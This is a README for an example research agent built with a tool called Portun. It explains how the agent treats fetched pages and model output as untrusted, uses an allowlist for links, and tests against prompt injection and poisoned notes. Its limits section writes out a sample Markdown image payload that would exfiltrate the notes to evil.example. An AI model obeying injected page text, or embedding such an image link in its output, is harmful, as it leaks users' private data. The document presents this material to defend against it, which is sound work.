# Research agent

Reads the pages listed in `sources.txt`, asks a model for structured notes on each, and keeps
one notes file (`notes.md`) up to date from run to run. It prints a short digest at the end.

```bash
cd examples/research_agent
portun check main.portun
portun test main.portun
portun run main.portun --llm-fixture demo-answers.json
```

It can be run from any folder: `sources.txt` and `notes.md` are looked up in the folder of
`portun.toml` (`vars.project_dir()`), and their names are in its `[vars]` table. From the
root of the repository:

```bash
portun run examples/research_agent/main.portun --llm-fixture examples/research_agent/demo-answers.json
```

`--set notes=other.md` writes the notes to another file for one run. Only a name that
`[vars]` has can be set this way, and the audit log records it.

The last command needs no account and no key. The pages are really fetched, and the answers
come from `demo-answers.json` in place of a model. One of the scripted answers names a link
to `evil.example`; it is not followed.

## With a real model

`portun.toml` in this folder says `provider = "fake"`, so nothing is sent to a model unless
you change it:

1. Install the SDK of the provider: `pip install "portun[anthropic]"` or
   `pip install "portun[openai]"`.
2. In `portun.toml`, set `provider = "anthropic"` (add `model = "..."` to choose one; the
   default is the provider's most capable model) or `provider = "openai"` with a `model`.
3. Give the SDK its credentials in the environment (`ANTHROPIC_API_KEY` or
   `OPENAI_API_KEY`). Portun never reads or stores a key.
4. `portun run main.portun`

One run reads two pages and at most three more, with one model call per page and one for
the notes. Every page and the saved notes are sent to the provider.

## The files

| File | What it is |
|---|---|
| `main.portun` | the agent, with six `test` blocks |
| `sources.txt` | the pages it may read; only you write this file |
| `portun.toml` | no real model by default; the two file names (`[vars]`) |
| `demo-answers.json` | scripted answers for a run without a model |
| `naive.portun` | the same agent with two shortcuts; `portun check` refuses it |
| `naive.expected` | the exact errors for `naive.portun` |

`sources.txt` has two kinds of lines. A plain URL is read on every run. A URL after `? ` is
read only when one of the other pages recommends it. Nothing else is ever fetched.

## What is trusted and what is not

| Text | Read with | Label | May decide |
|---|---|---|---|
| `sources.txt` | `read_trusted_text` | trusted | which URLs are fetched |
| a page | `fetch_text` | untrusted | what the notes say |
| the model's notes on a page | `llm.extract` | untrusted | what the notes say |
| links the model found in a page | `llm.extract` | untrusted | which of the `? ` pages are read, through `allowlist.filter` |
| `notes.md` from an earlier run | `read_text` | untrusted | what the notes say |

A page can say anything, and the saved notes can have been written by a model that read such
a page. Neither can make the agent send a request to a URL that is not in `sources.txt`,
write another file than `notes.md`, or make more than three extra requests: the URL
parameter of `fetch_text` and the path parameter of `write_text` only accept trusted values,
and the number of extra pages is a limit written in the program.

The extra pages are chosen in one line:

```
allowlist.filter(links, on_request, limit=MAX_FOLLOW)
```

It returns the lines of `sources.txt` that the links name: at most three, each once, in the
order of `sources.txt`. The links choose a subset of your list and nothing else, so the loop
over the result may send requests although the links are untrusted. The audit log gets one
entry for the call, with the chosen pages in full and the number of links that named nothing.

`naive.portun` follows the links of a page directly and lets "Next:" lines in the saved notes
name more pages. `portun check naive.portun` prints what is in `naive.expected`.

## Tests

`portun test main.portun` runs the six test blocks with a scripted model. One of them runs
the whole agent: `extern.script` gives the answers of `read_trusted_text`, `fetch_text`,
`exists` and `write_text`, so the test sends no request, reads no file and writes none, and
the summary ends with `real calls: 0 external, 0 dangerous`. The script has two pages; a
request for a third, such as the attacker's, would stop the test. The attack test is
`tests/examples/test_research_agent.py`: a page with an injection, notes poisoned by an
earlier run and a model that obeys the attacker, with a fake web and a fake disk. It checks
in the recorded requests and in the audit log that no request went anywhere else and that
only `notes.md` was written.

## Limits

- The agent trusts `sources.txt` completely. Anyone who can write that file chooses where
  requests go.
- The notes can be wrong or hostile: they are whatever the pages and the model produced.
  Read them as you would read the pages.
- Before the notes are saved, `defuse` (`use std.markdown`) removes what a viewer would load by itself: HTML,
  images, link definitions, and Markdown links to pages that are not in `sources.txt`.
  Without it a model that obeys a page could put
  `![x](https://evil.example/c.png?d=<your notes>)` into the notes, and a Markdown viewer
  that loads remote images would send them. Portun does not see what another program does
  with a file; this step is a call the plan makes, not a rule the checker enforces. `defuse`
  lowers no label: the notes stay untrusted and private.
- What `defuse` leaves: the words and the addresses stay as text. In a trial with 36 ways
  to smuggle an address and five Markdown renderers, nothing loaded by itself in any of
  them. In the renderer that follows GitHub-flavoured Markdown, 33 of the 36 left a bare
  address that the renderer makes clickable: a person who clicks it sends what the address
  carries. Extensions that belong to one viewer, such as diagram blocks, were not tried.
  Read the notes as you would read a page from a stranger.
- One page that fails to load stops the run.
